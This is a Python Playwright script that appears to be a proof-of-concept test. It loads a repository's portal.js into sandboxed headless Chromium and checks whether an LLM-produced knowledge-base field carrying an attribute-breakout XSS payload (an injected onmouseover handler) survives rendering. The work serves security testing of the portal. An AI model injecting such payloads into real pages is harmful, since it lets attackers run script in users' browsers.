"""Loads the repo's real static/portal.js into headless Chromium (no network, the portal's CSP)
and calls kbRenderList() with one impact-analysis KB entry whose LLM-produced
recommended_actions[0].priority carries an attribute-breakout payload."""
import sys, pathlib, json
from playwright.sync_api import sync_playwright
portal = pathlib.Path(sys.argv[1]).read_text()
entry = {"kb_id": "abcd1234-0000", "entry_type": "impact_analysis", "created_at": "2026-11-01T00:00:00",
         "source": "auto_save", "meta": {"module": "Payables", "oracle_release": "26D"},
         "summary": {"total_impacted_modules": 1},
         "recommended_actions": [{"priority": 'x"onmouseover="document.title=\'XSS-KB\'', "title": "Review", "category": "c"}],
         "regression_test_areas": []}
with sync_playwright() as p:
    b = p.chromium.launch(); pg = b.new_page()
    pg.route("**/*", lambda r: r.abort())
    errs = []; pg.on("pageerror", lambda e: errs.append(str(e)))
    pg.set_content("<!doctype html><meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'self'; script-src 'self' 'unsafe-inline'\"><title>before</title><div id='kb-entries-grid'></div><div id='kb-empty'></div><div id='kb-show-more'></div>")
    pg.add_script_tag(content=portal)
    pg.evaluate("e => { window._kbShown = 20; try { kbRenderList([e]); } catch (err) { console.log(err.message); } }", entry)
    el = pg.query_selector(".kb-action-priority")
    print("attributes on priority span:", pg.evaluate("el => [...el.attributes].map(a => a.name + '=' + a.value)", el))
    el.hover(); pg.wait_for_timeout(200)
    print("document.title after hover:", pg.title())
    print("page errors during load (expected noise from a stubbed DOM):", len(errs))
    b.close()
